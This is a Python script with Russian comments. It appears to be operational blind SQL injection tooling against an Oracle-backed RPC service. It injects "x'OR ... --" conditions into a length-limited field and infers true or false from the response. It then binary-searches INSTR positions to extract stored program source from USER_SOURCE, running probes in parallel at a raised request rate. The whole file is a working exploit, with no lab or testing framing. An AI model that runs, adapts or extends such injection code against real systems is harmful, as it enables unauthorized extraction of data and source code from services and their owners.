"""Позиция токена в строке USER_SOURCE — по слепому каналу.

Задача: узнать, где в строке запроса стоит имя колонки, не читая строку
целиком. Раз между соседними именами — это запятая с пробелом, поэтому по
позициям имён восстанавливается длина неназванных колонок, а длина резко
сокращает перебор имён-кандидатов.

INSTR над колонкой LONG работает и без SUBSTR(TEXT,1) — проверено пробой:
«EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=520 AND INSTR(TEXT,'UN')!=0)»
даёт истину, тогда как та же форма с SUBSTR тоже истинна, а счётчик строк
LINE=520 показывает 21 объект. Поэтому условие короче на десять знаков, и
в лимит поля помещается полное имя токена вместе с проверкой позиции:

  EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=520 AND INSTR(TEXT,'UNP') BETWEEN 1 AND 99)
— 87 знаков при лимите 100.

Номер LINE не уникален: строка 520 есть у 21 объекта. Поэтому условие
истинно для любой строки с таким LINE, и измеренная позиция принадлежит
той строке, где токен встречается. Скрипт считает, сколько строк с данным
LINE содержат токен, и предупреждает, если строка не одна.
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 600.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
MAXPOS = 199


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def truth(cond, attempts=2):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=20)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('условие не проверено (%s)' % last)


def token_fit(line, token):
    """Самая длинная подстрока токена, для которой условие помещается."""
    for size in range(len(token), 1, -1):
        frag = token[:size]
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
                "INSTR(TEXT,'%s') BETWEEN 1 AND %d)" % (line, frag, MAXPOS))
        if payload_len(cond) <= LIMIT:
            return frag
    raise ValueError('токен не помещается в лимит поля')


def probe_cond(line, frag):
    return ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
            "INSTR(TEXT,'%s') BETWEEN %%d AND %%d)" % (line, frag))


def rows_with_token(line, token):
    """Сколько строк с номером LINE содержат токен ('one'/'many'/'none'/None).

    Больше одной строки — позиция токена неоднозначна: условие истинно для
    любой из них, и найденное место может принадлежать чужому объекту.
    """
    inner = ("(SELECT COUNT(*) FROM USER_SOURCE WHERE LINE=%d AND "
             "INSTR(TEXT,'%s')!=0)" % (line, token))
    one = "(%s) BETWEEN 1 AND 1" % inner
    many = "(%s) BETWEEN 2 AND 99" % inner
    if payload_len(one) > LIMIT and payload_len(many) > LIMIT:
        return None
    inventory.GATE.wait()
    if payload_len(one) <= LIMIT and truth(one):
        return 'one'
    if payload_len(many) <= LIMIT and truth(many):
        return 'many'
    return 'none'


def position(line, token, maxpos=MAXPOS):
    """Позиция токена в строке (1-based) либо None.

    Поиск двоичный по монотонному предикату «первое вхождение не дальше
    середины», поэтому значение находится точно, а не по совпадению границ.
    """
    frag = token_fit(line, token)
    cond = probe_cond(line, frag)
    lo, hi = 1, maxpos
    while lo < hi:
        mid = (lo + hi) // 2
        inventory.GATE.wait()
        if truth(cond % (1, mid)):
            hi = mid
        else:
            lo = mid + 1
    inventory.GATE.wait()
    exact = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
             "INSTR(TEXT,'%s')=%d)" % (line, frag, lo))
    if not truth(exact):
        return None, frag
    return lo, frag


def has_token(line, token):
    """Есть ли токен в строке (одна проба)."""
    cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
            "INSTR(TEXT,'%s')!=0)" % (line, token))
    if payload_len(cond) > LIMIT:
        raise ValueError('условие не помещается в лимит поля')
    inventory.GATE.wait()
    return truth(cond)


def scan(token, first=1, last=1200, workers=24):
    """Номера строк USER_SOURCE, где встречается токен.

    Проба на строку — один запрос, поэтому строки опрашиваются параллельно.
    """
    def one(line):
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND "
                "INSTR(TEXT,'%s')!=0)" % (line, token))
        if payload_len(cond) > LIMIT:
            return line, None
        inventory.GATE.wait()
        try:
            return line, truth(cond)
        except Exception:  # noqa: BLE001
            return line, None

    hits = []
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for line, ok in pool.map(one, range(first, last + 1)):
            if ok:
                hits.append(line)
    return hits


def main():
    if sys.argv[1] == 'scan':
        token = sys.argv[2]
        first = int(sys.argv[3]) if len(sys.argv) > 3 else 1
        last = int(sys.argv[4]) if len(sys.argv) > 4 else 1200
        hits = scan(token, first, last)
        print('строки с %r: %s' % (token, hits or 'нет'), flush=True)
        print(json.dumps(hits))
        return

    line = int(sys.argv[1])
    tokens = sys.argv[2:]

    def one(token):
        try:
            pos, frag = position(line, token)
        except Exception as exc:  # noqa: BLE001
            return token, None, None, 'ошибка: %s' % str(exc)[:60]
        try:
            rows = rows_with_token(line, token)
        except Exception:  # noqa: BLE001
            rows = None
        return token, pos, rows, frag

    out = {}
    with ThreadPoolExecutor(max_workers=8) as pool:
        for token, pos, rows, frag in pool.map(one, tokens):
            note = ''
            if rows is None:
                note = ' (счётчик строк не помещается — неоднозначность не проверена)'
            elif rows == 'many':
                note = ' (ВНИМАНИЕ: токен в нескольких строках — позиция неоднозначна)'
            elif rows == 'none':
                note = ' (токен в строке не найден)'
            out[token] = pos
            print('%-16s позиция %-6s фрагмент %-10r строк %-5s%s'
                  % (token, pos, frag, rows, note), flush=True)
    print(json.dumps(out, ensure_ascii=False))


if __name__ == '__main__':
    main()
